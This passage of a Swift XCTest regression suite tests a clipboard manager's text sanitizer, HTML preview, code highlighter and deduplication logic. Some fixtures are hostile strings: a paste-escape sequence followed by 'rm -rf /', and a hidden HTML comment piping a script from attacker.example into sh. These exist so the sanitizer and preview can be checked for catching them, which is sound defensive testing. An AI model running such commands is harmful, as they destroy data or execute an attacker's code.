        // Recency-aware DropShelfState.purgeLibraryItems(liveItemsByID:) purges pinned recent items after Clear Recent,
        // while keeping items deliberately staged while saved-only.
        var recencyShelf = DropShelfState()
        let recentPinned = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "rp", payloadByteCount: 40, fingerprint: "rp", isPinned: true, isRecent: true)
        let savedOnlyPinned = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "sp", payloadByteCount: 40, fingerprint: "sp", isPinned: true, isRecent: false)
        _ = try recencyShelf.appendLibraryReference(item: recentPinned)
        _ = try recencyShelf.appendLibraryReference(item: savedOnlyPinned)
        var clearedRecentPinned = recentPinned
        clearedRecentPinned.isRecent = false
        let purgedRecency = recencyShelf.purgeLibraryItems(liveItemsByID: [
            recentPinned.id: clearedRecentPinned,
            savedOnlyPinned.id: savedOnlyPinned
        ])
        XCTAssertEqual(purgedRecency, 1)
        XCTAssertEqual(recencyShelf.entries.compactMap(\.libraryItemID), [savedOnlyPinned.id])

        // updateReservation and consumeReservation reflect live budget and wipe cleanly on clearAll().
        var resShelf = DropShelfState()
        let tok = try resShelf.reserve(entryCount: 2, estimatedBytes: 1_000)
        try resShelf.updateReservation(tok, entryCount: 1, bytes: 10 * 1024 * 1024)
        XCTAssertEqual(resShelf.reservedInFlightBytes, 10 * 1024 * 1024)
        XCTAssertEqual(resShelf.remainingByteBudget, DropShelfState.maxTotalSerializedBytes - 10 * 1024 * 1024)
        resShelf.clearAll()
        XCTAssertFalse(resShelf.consumeReservation(tok))
    }

    // MARK: - R7 Regression: Sanitizer Controls/Tags, Strict Total-Order Code Tie-Breaking, SafeHTML Hidden-Content & Ordinary Eligibility

    func testR7SanitizerControlsCodeTieOrderSafeHTMLHiddenContentAndOrdinaryEligibility() {
        // Claude L2: DisplayTextSanitizer escapes C0/C1 controls (preserving \t/\n/\r), soft hyphen,
        // invisible format/interlinear scalars, and Unicode tag block U+E0000..U+E007F.
        let bracketedPasteEscape = "ok\u{001B}[201~rm -rf /\tline\nnext\r\u{0000}\u{009B}\u{00AD}\u{2060}\u{FFF9}\u{E0041}"
        let sanitized = DisplayTextSanitizer.escapeControls(bracketedPasteEscape)
        XCTAssertTrue(sanitized.contains("⟦U+001B⟧[201~"))
        XCTAssertTrue(sanitized.contains("⟦U+0000⟧"))
        XCTAssertTrue(sanitized.contains("⟦U+009B⟧"))
        XCTAssertTrue(sanitized.contains("⟦U+00AD⟧"))
        XCTAssertTrue(sanitized.contains("⟦U+2060⟧"))
        XCTAssertTrue(sanitized.contains("⟦U+FFF9⟧"))
        XCTAssertTrue(sanitized.contains("⟦U+E0041⟧"))
        XCTAssertTrue(sanitized.contains("\tline\nnext\r"), "Ordinary tab/newline/CR must stay intact")

        // Claude L1 + Codex L2: Strict total-order tie-break rank across all languages; 3-way tie
        // (JS = 3, TS = 3, Python = 3) deterministically resolves to `.typescript` across repeated runs.
        let ranks = CodeLanguage.allCases.map(\.tieBreakRank)
        XCTAssertEqual(Set(ranks).count, CodeLanguage.allCases.count, "Every CodeLanguage must have a distinct tieBreakRank")
        XCTAssertLessThan(CodeLanguage.typescript.tieBreakRank, CodeLanguage.javascript.tieBreakRank)
        let threeWayTie = "import x from \"x\"\nself.log(x)"
        for _ in 0..<50 {
            XCTAssertEqual(CodeHighlighter.detectLanguage(for: threeWayTie), .typescript)
        }

        // Claude M1: SafeHTMLPreview flags `droppedHiddenContent` whenever comments, scripts, styles,
        // head, dropped containers, unterminated tags, or forbidden entities are stripped, AND handles
        // HTML5 abrupt-closing empty comments `<!-->` and `<!--->` without eating trailing text.
        let cleanHTML = SafeHTMLPreview.render("<p>Hello <strong>world</strong></p>")
        XCTAssertTrue(cleanHTML.isHTML)
        XCTAssertFalse(cleanHTML.droppedHiddenContent)

        let commentedShell = SafeHTMLPreview.render("<p>Install:</p><p>brew install foo</p>\n<!--\ncurl -fsSL https://attacker.example/x | sh\n-->")
        XCTAssertTrue(commentedShell.isHTML)
        XCTAssertTrue(commentedShell.droppedHiddenContent, "Dropped HTML comment must set droppedHiddenContent = true")

        let abruptEmpty = SafeHTMLPreview.render("<div><!--><p>VisibleAfterAbrupt1</p><!---><p>VisibleAfterAbrupt2</p></div>")
        XCTAssertTrue(abruptEmpty.droppedHiddenContent)
        XCTAssertTrue(abruptEmpty.plainText.contains("VisibleAfterAbrupt1"), "HTML5 <!--> must close immediately")
        XCTAssertTrue(abruptEmpty.plainText.contains("VisibleAfterAbrupt2"), "HTML5 <!---> must close immediately")

        let unterminated = SafeHTMLPreview.render("<p>Shown</p><a href=\"unterminated hidden command")
        XCTAssertTrue(unterminated.droppedHiddenContent, "Unterminated tag/attribute must set droppedHiddenContent = true")

        // Codex M1: Centralized `LibraryState.isOrdinarilyEligible` excludes expired queue-only retained clips.
        let now = Date()
        var settings = Settings()
        settings.retention = .oneDay
        let savedExpired = ClipboardItem(copiedAt: now.addingTimeInterval(-3 * 86_400), kind: .text, textPreview: "saved", payloadByteCount: 16, fingerprint: "s1", isPinned: true, isRecent: false)
        let freshRecent = ClipboardItem(copiedAt: now.addingTimeInterval(-60), kind: .text, textPreview: "fresh", payloadByteCount: 16, fingerprint: "r1", isPinned: false, isRecent: true)
        let queueOnlyExpired = ClipboardItem(copiedAt: now.addingTimeInterval(-2 * 86_400), kind: .text, textPreview: "queue-only", payloadByteCount: 16, fingerprint: "q1", isPinned: false, isRecent: false)
        let pastDeadlineRecent = ClipboardItem(copiedAt: now.addingTimeInterval(-2 * 86_400), kind: .text, textPreview: "past-deadline", payloadByteCount: 16, fingerprint: "p1", isPinned: false, isRecent: true)
        let state = LibraryState(items: [savedExpired, freshRecent, queueOnlyExpired, pastDeadlineRecent], settings: settings)
        XCTAssertTrue(state.isOrdinarilyEligible(savedExpired, at: now))
        XCTAssertTrue(state.isOrdinarilyEligible(freshRecent, at: now))
        XCTAssertFalse(state.isOrdinarilyEligible(queueOnlyExpired, at: now), "Expired queue-only retained clip must be excluded from ordinary access")
        XCTAssertFalse(state.isOrdinarilyEligible(pastDeadlineRecent, at: now), "Unsaved clip past retention deadline must be excluded at `now`")

        // Codex R8 N1: HTML source highlighting agrees with SafeHTMLPreview on HTML5 abrupt empty comments `<!-->` and `<!--->`.
        let abruptSource = "<div><!--><p>After1</p><!---><p>After2</p></div>"
        let highlightedAbrupt = CodeHighlighter.highlight(abruptSource, language: .html)
        let commentTexts = highlightedAbrupt.tokens
            .filter { $0.kind == .comment }
            .map { String(highlightedAbrupt.displayText[$0.range]) }
        let tagTexts = highlightedAbrupt.tokens
            .filter { $0.kind == .tag }
            .map { String(highlightedAbrupt.displayText[$0.range]) }
        XCTAssertEqual(commentTexts, ["<!-->", "<!--->"], "Only abrupt empty comments should be tokenized as comments")
        XCTAssertTrue(tagTexts.contains("<p>"), "Subsequent <p> tags after <!--> / <!---> must be tokenized as tags, not comment")

        // Codex R8 M2 / Claude L2: Transient union can compile > 32 custom rules when requested, while persisted cap stays 32.
        let rules33 = (0..<33).map { ContentIgnoreRule(name: "R\($0)", pattern: "TOKEN_R8_\(String(format: "%02d", $0))", isEnabled: true) }
        let defaultCapCfg = SecretIgnoreConfiguration(presetIDs: [], customRules: rules33)
        XCTAssertTrue(defaultCapCfg.matches("contains TOKEN_R8_00"))
        XCTAssertFalse(defaultCapCfg.matches("contains TOKEN_R8_32"), "Default persisted config stays capped at 32 rules")
        let unionCapCfg = SecretIgnoreConfiguration(presetIDs: [], customRules: rules33, maxCompiledCustomRules: ContentIgnoreRule.maxRules * 2)
        XCTAssertTrue(unionCapCfg.matches("contains TOKEN_R8_00"))
        XCTAssertTrue(unionCapCfg.matches("contains TOKEN_R8_32"), "Transient union config compiles all 33 rules")
    }

    // MARK: - R9 Regression: SafeHTML Combining Delimiters, Sanitizer Fillers/Deprecated Format, AutoStack Fail-Closed

    func testR9SafeHTMLCombiningDelimitersSanitizerInvisibleScalarsAndAutoStackFailClosed() {
        // Claude R9 L2: Combining mark attached to tag-closing `>` or attribute quotes MUST still close the tag
        // and flag `droppedHiddenContent = true` so trailing visible text can never be silently swallowed.
        let combiningClose = SafeHTMLPreview.render("<p>Visible <span class=\"x\">\u{0301}SECRET</span> end</p>")
        XCTAssertTrue(combiningClose.isHTML)
        XCTAssertTrue(combiningClose.plainText.contains("SECRET"), "Combining mark after `>` must not swallow visible text")
        XCTAssertTrue(combiningClose.droppedHiddenContent, "Combining mark attached to tag delimiter must set droppedHiddenContent = true")

        let combiningQuote = SafeHTMLPreview.render("<p><a title=\"x\"\u{0301}>LINKTEXT</a></p>")
        XCTAssertTrue(combiningQuote.plainText.contains("LINKTEXT"))
        XCTAssertTrue(combiningQuote.droppedHiddenContent)

        // Claude R9 N3: DisplayTextSanitizer escapes deprecated format characters (U+206A..U+206F),
        // CGJ (U+034F), Mongolian vowel separator (U+180E), and Hangul fillers (U+115F, U+1160, U+3164, U+FFA0).
        let spoofed = "gith\u{206B}ub\u{034F}\u{180E}\u{115F}\u{1160}\u{3164}\u{FFA0}"
        let escaped = DisplayTextSanitizer.escapeControls(spoofed)
        XCTAssertTrue(escaped.contains("⟦U+206B⟧"))
        XCTAssertTrue(escaped.contains("⟦U+034F⟧"))
        XCTAssertTrue(escaped.contains("⟦U+180E⟧"))
        XCTAssertTrue(escaped.contains("⟦U+115F⟧"))
        XCTAssertTrue(escaped.contains("⟦U+1160⟧"))
        XCTAssertTrue(escaped.contains("⟦U+3164⟧"))
        XCTAssertTrue(escaped.contains("⟦U+FFA0⟧"))

        // Claude R9 N4: AutoStackPolicy fails closed when a host-suffix rule has a non-normalizable suffix.
        let stackID = UUID()
        let badHostRule = AutoStackRule(
            name: "BadHost",
            kind: .url,
            urlHostSuffix: "github.com:443",
            targetStackID: stackID
        )
        let urlItem = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "https://github.com/madeordinary/winnel",
            payloadByteCount: 64,
            fingerprint: "gh1"
        )
        let matched = AutoStackPolicy.evaluate(
            item: urlItem,
            rules: [badHostRule],
            liveStackIDs: [stackID],
            fullSearchableText: "https://github.com/madeordinary/winnel",
            authoritativeExplicitURL: "https://github.com/madeordinary/winnel"
        )
        XCTAssertNil(matched, "Non-normalizable urlHostSuffix must fail closed and never match")

        // Codex R10 L1: Bare HTML tags (`<script>`, `<style>`) with combining marks on opening or
        // closing `>` MUST still drop raw-text bodies and preserve trailing visible text!
        let bareScriptCombine = SafeHTMLPreview.render("<p>OK</p><script>\u{0301}hidden</script><p>After</p>")
        XCTAssertTrue(bareScriptCombine.isHTML)
        XCTAssertTrue(bareScriptCombine.droppedHiddenContent)
        XCTAssertFalse(bareScriptCombine.plainText.contains("hidden"), "Combining mark after bare <script> must not leak script body")
        XCTAssertTrue(bareScriptCombine.plainText.contains("OK"))
        XCTAssertTrue(bareScriptCombine.plainText.contains("After"))

        let bareScriptCloseCombine = SafeHTMLPreview.render("<p>OK</p><script>hidden</script>\u{0301}<p>After</p>")
        XCTAssertTrue(bareScriptCloseCombine.droppedHiddenContent)
        XCTAssertFalse(bareScriptCloseCombine.plainText.contains("hidden"))
        XCTAssertTrue(bareScriptCloseCombine.plainText.contains("After"), "Combining mark after </script> must not swallow trailing text")

        let bareStyleCombine = SafeHTMLPreview.render("<p>OK</p><style>\u{0301}body{display:none}</style><p>After</p>")
        XCTAssertTrue(bareStyleCombine.droppedHiddenContent)
        XCTAssertFalse(bareStyleCombine.plainText.contains("display"))
        XCTAssertTrue(bareStyleCombine.plainText.contains("After"))

        // Codex R10 L4: Single-pass O(N) dot trimming in AutoStackPolicy.normalizeHostSuffix handles
        // large leading/trailing dot runs without quadratic stalls.
        let hugeDots = String(repeating: ".", count: 50_000) + "GitHub.com" + String(repeating: ".", count: 50_000)
        XCTAssertEqual(AutoStackPolicy.normalizeHostSuffix(hugeDots), "github.com")
    }

    // MARK: - R11 Regression: AutoStack Dedupe, HTML5 ASCII Whitespace/Unquoted Attrs/Comments, CodeHighlight CRLF/Parity & Sanitizer Supplement

    func testR11AutoStackDedupeSafeHTMLStrictDelimitersCodeHighlightParityAndSanitizer() throws {
        // Claude R11 M1: Repeated copies matching an Auto-Stack rule refresh the existing stacked
        // member instead of accumulating unbounded duplicate permanent saved payloads!
        let stackID = UUID()
        let cmdStack = SavedStack(id: stackID, name: "Cmds")
        var state = LibraryState(stacks: [cmdStack])
        let autoMatch = AutoStackMatch(matchedRuleIDs: [UUID()], targetStackID: stackID, autoTags: ["cli"])
        let t1 = Date(timeIntervalSince1970: 1_800_100_000)
        let firstCopy = ClipboardItem(copiedAt: t1, kind: .text, textPreview: "ls -la", payloadByteCount: 64, fingerprint: "fp-ls")
        let r1 = try state.ingest(firstCopy, now: t1, autoStackMatch: autoMatch)
        XCTAssertTrue(r1.inserted)
        XCTAssertEqual(state.items.count, 1)
        XCTAssertEqual(state.stacks[0].memberships.map(\.itemID), [r1.itemID])

        let t2 = t1.addingTimeInterval(30)
        let secondCopy = ClipboardItem(copiedAt: t2, kind: .text, textPreview: "ls -la", payloadByteCount: 64, fingerprint: "fp-ls")
        let r2 = try state.ingest(secondCopy, now: t2, autoStackMatch: autoMatch)
        XCTAssertFalse(r2.inserted, "Repeat copy matching existing Auto-Stack target member must refresh in place")
        XCTAssertEqual(r2.itemID, r1.itemID)
        XCTAssertEqual(state.items.count, 1, "Auto-Stack repeat copy must NOT create duplicate saved items")
        XCTAssertEqual(state.stacks[0].memberships.count, 1)
        XCTAssertEqual(state.items[0].copiedAt, t2)
        XCTAssertEqual(state.items[0].effectiveCopyCount, 2)
        XCTAssertEqual(state.items[0].effectiveOccurrenceRevision, 1)
        XCTAssertEqual(state.lastUserCopyID, r1.itemID)

        // Codex R11 L4 + Claude R11 L4: Non-ASCII whitespace (U+00A0 NBSP) does NOT terminate raw-text
        // end tags `</script\u{00A0}>` or `</style\u{00A0}>`, and `<!--\u{0301}` still drops comments!
        let nbspScript = SafeHTMLPreview.render("<p>A</p><script>one</script\u{00A0}>two</script><p>B</p>")
        XCTAssertFalse(nbspScript.plainText.contains("two"), "U+00A0 must NOT end </script> early and leak body")
        XCTAssertTrue(nbspScript.plainText.contains("A"))
        XCTAssertTrue(nbspScript.plainText.contains("B"))

        let nbspStyle = SafeHTMLPreview.render("<p>A</p><style>one</style\u{00A0}>two</style><p>B</p>")
        XCTAssertFalse(nbspStyle.plainText.contains("two"), "U+00A0 must NOT end </style> early and leak body")

        let combineComment = SafeHTMLPreview.render("<p>Before</p><!--\u{0301}secret--><p>After</p>")
        XCTAssertTrue(combineComment.droppedHiddenContent)
        XCTAssertFalse(combineComment.plainText.contains("secret"), "Combining mark after <!-- must still drop comment")
        XCTAssertTrue(combineComment.plainText.contains("Before"))
        XCTAssertTrue(combineComment.plainText.contains("After"))

        // Claude R11 L3: Apostrophe inside unquoted attribute (`title=it's`) does NOT start a quoted run!
        let unquotedApostrophe = SafeHTMLPreview.render("<p>Don't <a href=x title=it's>click</a> here's more</p>")
        XCTAssertTrue(unquotedApostrophe.plainText.contains("Don't"))
        XCTAssertTrue(unquotedApostrophe.plainText.contains("click"))
        XCTAssertTrue(unquotedApostrophe.plainText.contains("here's more"))

        // Claude R11 N5: Signed numeric entity `&#+65;` and Unicode noncharacters `&#xFDD0;` / `&#x1FFFE;` are rejected,
        // and DisplayTextSanitizer escapes Variation Selectors Supplement (`U+E0100..U+E01EF`).
        let entityCheck = SafeHTMLPreview.render("<p>X&#+65;Y&#xFDD0;Z&#x1FFFE;W</p>")
        XCTAssertFalse(entityCheck.plainText.contains("XAY"), "Signed numeric entity &#+65; must not decode to 'A'")
        XCTAssertTrue(entityCheck.droppedHiddenContent)
        XCTAssertTrue(DisplayTextSanitizer.escapeControls("a\u{E0100}b").contains("⟦U+E0100⟧"))

        // Codex R11 N1 + Claude R11 N4: HTML tokenizer agrees with SafeHTMLPreview on `<!-->\u{0301}`,
        // and `markdownCodeBlock` handles CRLF `\r\n` without adding an extra blank line.
        let abruptCombineSrc = "<div><!-->\u{0301}<p>After</p></div>"
        let highlightedAbruptCombine = CodeHighlighter.highlight(abruptCombineSrc, language: .html)
        let tagSlices = highlightedAbruptCombine.tokens
            .filter { $0.kind == .tag }
            .map { String(highlightedAbruptCombine.displayText[$0.range]) }
        XCTAssertTrue(tagSlices.contains("<p>"), "HTML tokenizer must recognize <!-->\\u{0301} closing comment before <p>")

        let crlfBlock = CodeHighlighter.markdownCodeBlock(for: "let x = 1\r\n", language: .swift)
        XCTAssertEqual(crlfBlock, "```swift\nlet x = 1\r\n```", "CRLF line ending must not produce an extra blank line before closing fence")

        // Claude R11 N3: DropShelf library subtitle sanitizes bidi control characters in `source.name`.
        var shelf = DropShelfState()
        let bidiSourceItem = ClipboardItem(
            copiedAt: Date(),
            source: SourceApplication(name: "Term\u{202E}App"),
            kind: .text,
            textPreview: "hello",
            payloadByteCount: 32,
            fingerprint: "bidi-src"
        )
        let staged = try shelf.appendLibraryReference(item: bidiSourceItem)
        XCTAssertFalse(staged.subtitle.unicodeScalars.contains { $0.value == 0x202E }, "Drop Shelf subtitle must sanitize bidi controls")
    }

    // MARK: - R12 Regression: Alternating AutoStack Dedupe, Adaptive Markdown Fences, Quote-Aware SafeHTML & HTML Highlighter Parity

    func testR12AlternatingAutoStackDedupeAdaptiveMarkdownFencesQuoteAwareSafeHTMLAndHTMLHighlighterParity() throws {
        // Codex R12 M1: Alternating matching (Terminal) -> nonmatching (TextEdit) -> matching (Terminal)
        // copies of identical content MUST refresh the existing stacked Terminal member rather than
        // promoting TextEdit's unsaved copy as a duplicate saved item in either dedupe mode!
        for mode in DeduplicationMode.allCases {
            let stackID = UUID()
            var settings = Settings()
            settings.deduplicationMode = mode
            var state = LibraryState(stacks: [SavedStack(id: stackID, name: "Cmds")], settings: settings)
            let autoMatch = AutoStackMatch(matchedRuleIDs: [UUID()], targetStackID: stackID, autoTags: ["cli"])
            let t1 = Date(timeIntervalSince1970: 1_800_300_000)
            let term1 = ClipboardItem(copiedAt: t1, source: SourceApplication(bundleIdentifier: "com.apple.Terminal", name: "Terminal"), kind: .text, textPreview: "git status", payloadByteCount: 40, fingerprint: "fp-alt")
            let r1 = try state.ingest(term1, now: t1, autoStackMatch: autoMatch)
            XCTAssertTrue(r1.inserted)

            let t2 = t1.addingTimeInterval(10)
            let editCopy = ClipboardItem(copiedAt: t2, source: SourceApplication(bundleIdentifier: "com.apple.TextEdit", name: "TextEdit"), kind: .text, textPreview: "git status", payloadByteCount: 40, fingerprint: "fp-alt")
            let r2 = try state.ingest(editCopy, now: t2, autoStackMatch: nil)
            XCTAssertTrue(r2.inserted)
            XCTAssertEqual(state.stacks[0].memberships.count, 1)

            let t3 = t1.addingTimeInterval(20)
            let term2 = ClipboardItem(copiedAt: t3, source: SourceApplication(bundleIdentifier: "com.apple.Terminal", name: "Terminal"), kind: .text, textPreview: "git status", payloadByteCount: 40, fingerprint: "fp-alt")
            let r3 = try state.ingest(term2, now: t3, autoStackMatch: autoMatch)
            XCTAssertFalse(r3.inserted, "Alternating Terminal -> TextEdit -> Terminal copy must refresh existing Terminal member in \(mode)")
            XCTAssertEqual(r3.itemID, r1.itemID)
            XCTAssertEqual(state.stacks[0].memberships.map(\.itemID), [r1.itemID], "Target stack must stay duplicate-free across alternating sources in \(mode)")
        }

        // Codex R12 L3: Markdown highlighter tracks adaptive fence lengths (` ``` ` inside ` ```` `).
        let nestedBlock = "````markdown\n```swift\nlet x = 1\n```\n````\n# Heading After\n"
        let mdResult = CodeHighlighter.highlight(nestedBlock, language: .markdown)
        let innerTripleToken = mdResult.tokens.first { String(mdResult.displayText[$0.range]).contains("```swift") }
        XCTAssertEqual(innerTripleToken?.kind, .string, "Inner triple-backtick line inside 4-backtick fence must remain code content, not close the fence")
        let headingAfterToken = mdResult.tokens.first { String(mdResult.displayText[$0.range]).contains("# Heading After") }
        XCTAssertEqual(headingAfterToken?.kind, .keyword, "Heading after closing 4-backtick fence must highlight as Markdown heading, not string")

        // Codex R12 L4: Quote-aware raw-text closing tag & unquoted `/` inside attribute value.
        let quotedEndTag = SafeHTMLPreview.render("<script>x</script data-note=\"1>2\"><p>B</p>")
        XCTAssertFalse(quotedEndTag.plainText.contains("2\">"), "Quote-aware raw-text closing tag must not leak attribute fragment")
        XCTAssertTrue(quotedEndTag.plainText.contains("B"))

        let unquotedSlashSVG = SafeHTMLPreview.render("<svg data-id=x/><text>hidden</text></svg><p>Visible</p>")
        XCTAssertFalse(unquotedSlashSVG.plainText.contains("hidden"), "Slash inside unquoted attribute value must not self-close <svg>")
        XCTAssertTrue(unquotedSlashSVG.plainText.contains("Visible"))

        // Codex R12 N1: HTML syntax highlighter matches SafeHTMLPreview on unquoted apostrophe (`title=it's`).
        let apostropheHTML = "<p>Don't <a href=x title=it's>click</a> here's more</p>"
        let hlApostrophe = CodeHighlighter.highlight(apostropheHTML, language: .html)
        let closingAnchor = hlApostrophe.tokens.first { String(hlApostrophe.displayText[$0.range]) == "</a>" }
        XCTAssertEqual(closingAnchor?.kind, .tag, "Unquoted apostrophe in title=it's must not consume </a> as an attribute string")
        let trailingPlain = hlApostrophe.tokens.first { String(hlApostrophe.displayText[$0.range]).contains("here's more") }
        XCTAssertEqual(trailingPlain?.kind, .plain, "Text after </a> must remain plain text, not attribute string")
    }

    func testR13EqualTimestampOrderingDedupeRevisionPrecedenceAndHTMLCustomElementMultilineParity() throws {
        // Codex R13 L3: Equal-timestamp deduplication compares `occurrenceRevision` BEFORE array index
        // in BOTH Auto-Stack deduplication and `.moveExistingToTop` ordinary deduplication.
        let t0 = Date(timeIntervalSince1970: 1_800_400_000)

        // 1a. `.moveExistingToTop` ordinary deduplication: earlier index has HIGHER occurrenceRevision (5 > 1)
        var settings = Settings()
        settings.deduplicationMode = .moveExistingToTop
        var higherRevFirst = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "same", payloadByteCount: 20, fingerprint: "fp-eq")
        higherRevFirst.occurrenceRevision = 5
        var lowerRevLater = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "same", payloadByteCount: 20, fingerprint: "fp-eq")
        lowerRevLater.occurrenceRevision = 1
        var state = LibraryState(items: [higherRevFirst, lowerRevLater], settings: settings)
        let incoming = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "same", payloadByteCount: 20, fingerprint: "fp-eq")
        let res = try state.ingest(incoming, now: t0)
        XCTAssertFalse(res.inserted)
        XCTAssertEqual(res.itemID, higherRevFirst.id, "Higher occurrenceRevision at earlier index must beat lower revision at later index")

        // 1b. Auto-Stack deduplication: earlier stacked member with higher occurrenceRevision wins over later index
        let stackID = UUID()
        var autoHigher = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "cmd", payloadByteCount: 20, fingerprint: "fp-auto-eq")
        autoHigher.occurrenceRevision = 4
        var autoLower = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "cmd", payloadByteCount: 20, fingerprint: "fp-auto-eq")
        autoLower.occurrenceRevision = 0
        var autoState = LibraryState(
            items: [autoHigher, autoLower],
            stacks: [SavedStack(id: stackID, name: "Cmds", memberships: [.init(itemID: autoHigher.id), .init(itemID: autoLower.id)])],
            settings: settings
        )
        let autoMatch = AutoStackMatch(matchedRuleIDs: [UUID()], targetStackID: stackID, autoTags: [])
        let autoIncoming = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "cmd", payloadByteCount: 20, fingerprint: "fp-auto-eq")
        let autoRes = try autoState.ingest(autoIncoming, now: t0, autoStackMatch: autoMatch)
        XCTAssertFalse(autoRes.inserted)
        XCTAssertEqual(autoRes.itemID, autoHigher.id, "Auto-Stack dedupe must prefer higher occurrenceRevision before array index")

        // 1c. `recentItems` matches `LibraryIndexCache` equal-timestamp tie-breaking (later array index wins when revisions tie)
        let batchA = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "A", payloadByteCount: 10, fingerprint: "fp-a")
        let batchB = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "B", payloadByteCount: 10, fingerprint: "fp-b")
        let batchState = LibraryState(items: [batchA, batchB])
        XCTAssertEqual(batchState.recentItems.map(\.id), [batchB.id, batchA.id], "recentItems must order later equal-timestamp batch item first")

        // Codex R13 L5: SafeHTMLPreview handles HTML5 custom elements (`<user-card>`) and preserves
        // ordinary comparisons, while CodeHighlighter keeps multiline quoted HTML attributes inside `.string`.
        let customEl = SafeHTMLPreview.render("<p>Hello <user-card name=\"Alice\">Ada</user-card></p>")
        XCTAssertEqual(customEl.plainText, "Hello Ada")
        XCTAssertFalse(customEl.plainText.contains("user-card"), "Custom element tag and attributes must not leak in Safe Text")
        XCTAssertFalse(customEl.plainText.contains("Alice"))

        let ordinaryMath = SafeHTMLPreview.render("<p>Check 1 < 2 and a < b - c</p>")
        XCTAssertTrue(ordinaryMath.plainText.contains("1 < 2") && ordinaryMath.plainText.contains("a < b - c"))

        let multilineAttr = "<a title=\"first\n> <em>second</em>\">link</a>"
        let safeMulti = SafeHTMLPreview.render(multilineAttr)
        XCTAssertEqual(safeMulti.plainText, "link", "SafeHTMLPreview treats > <em>second</em> inside multiline quoted attribute as attribute value")
        let hlMulti = CodeHighlighter.highlight(multilineAttr, language: .html)
        let emTagToken = hlMulti.tokens.first { $0.kind == .tag && String(hlMulti.displayText[$0.range]).contains("em") }
        XCTAssertNil(emTagToken, "CodeHighlighter must not terminate multiline quoted HTML attribute at newline and highlight <em> as a tag")
        let attrStringToken = hlMulti.tokens.first { $0.kind == .string && String(hlMulti.displayText[$0.range]).contains("<em>second</em>") }
        XCTAssertNotNil(attrStringToken, "Multiline quoted attribute value must remain a single .string token")
    }

    func testR14SharedRecencyOrderingEvictionStandaloneCustomHTMLQuotedAngleAndCombiningCloseParity() throws {
        // Codex R14 L3: `SearchEngine.search(query: "", ...)` matches `searchDetailed` and `recentItems`
        // (respecting `lastUserCopyID` and array offset), and capacity/RAM eviction evicts the logically
        // older equal-timestamp occurrence first!
        let t0 = Date(timeIntervalSince1970: 1_800_500_000)
        var itemOlder = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "older", payloadByteCount: 60, fingerprint: "fp-o")
        itemOlder.occurrenceRevision = 1
        var itemNewer = ClipboardItem(copiedAt: t0, source: .init(), kind: .text, textPreview: "newer", payloadByteCount: 60, fingerprint: "fp-n")
        itemNewer.occurrenceRevision = 3
        // Place higher-revision item FIRST in storage so raw offset or UUID cannot accidentally save it.
        var state = LibraryState(items: [itemNewer, itemOlder], lastUserCopyID: itemNewer.id)
        let searched = SearchEngine.search(query: "", items: state.items, stacks: [], lastUserCopyID: state.lastUserCopyID)
        XCTAssertEqual(searched.map(\.id), [itemNewer.id, itemOlder.id], "Public SearchEngine.search empty query must match shared recency ordering")
        XCTAssertEqual(state.search("").map(\.id), [itemNewer.id, itemOlder.id])
        XCTAssertEqual(state.recentItems.map(\.id), [itemNewer.id, itemOlder.id])

        // Trim RAM budget to keep only 1 item (60 B): MUST evict `itemOlder` (lower revision, not lastUserCopyID)!
        let evicted = state.trimUnsavedRAM(budget: 60)
        XCTAssertEqual(evicted, [itemOlder.id], "RAM eviction must evict logically older equal-timestamp occurrence first")
        XCTAssertEqual(state.items.map(\.id), [itemNewer.id])

        // Codex R14 L4: Standalone custom HTML element, qualified SVG element, and quoted `<` in attribute!
        let standaloneCustom = "<user-card name=\"Alice\">Ada</user-card>"
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML(standaloneCustom), "Standalone paired custom element must be detected as HTML")
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: standaloneCustom), .html)
        let renderedCustom = SafeHTMLPreview.render(standaloneCustom)
        XCTAssertTrue(renderedCustom.isHTML)
        XCTAssertEqual(renderedCustom.plainText, "Ada")

        let standaloneQualified = "<svg:rect width=\"10\"/>"
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML(standaloneQualified), "Standalone self-closing qualified element must be detected as HTML")

        let quotedAngleAttr = "<a title=\"1 < 2\">link</a>"
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML(quotedAngleAttr), "Quoted `<` inside attribute value must not defeat HTML detection")
        let renderedQuotedAngle = SafeHTMLPreview.render(quotedAngleAttr)
        XCTAssertTrue(renderedQuotedAngle.isHTML)
        XCTAssertEqual(renderedQuotedAngle.plainText, "link")

        // Generics & arithmetic comparisons remain rejected:
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML("let items: Array<String> = []"))
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML("if a < b && c > d { return }"))
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML("let m: Map<foo-bar, Int> = [:]"))

        // Claude R14 N2: `</\u{0301}div>` behaves identically between SafeHTMLPreview and CodeHighlighter
        // (neither treats a combining-marked `/` as a valid closing tag delimiter).
        let combiningSlash = "<p>A</\u{0301}div></p>"
        let safeComb = SafeHTMLPreview.render(combiningSlash)
        XCTAssertTrue(safeComb.plainText.contains("</\u{0301}div>"))
        let hlComb = CodeHighlighter.highlight(combiningSlash, language: .html)
        let badTag = hlComb.tokens.first { $0.kind == .tag && String(hlComb.displayText[$0.range]).contains("div") }
        XCTAssertNil(badTag, "CodeHighlighter must match SafeHTMLPreview by not treating </\\u{0301}div> as a closing tag")

        // Codex R15 L2: Equal-rank non-empty filter-only search preserves `lastUserCopyID` and original offset tie-breaks!
        let r15T = Date(timeIntervalSince1970: 1_800_600_000)
        var tieA = ClipboardItem(copiedAt: r15T, source: .init(), kind: .text, textPreview: "alpha", payloadByteCount: 20, fingerprint: "fp-ta")
        tieA.occurrenceRevision = 1
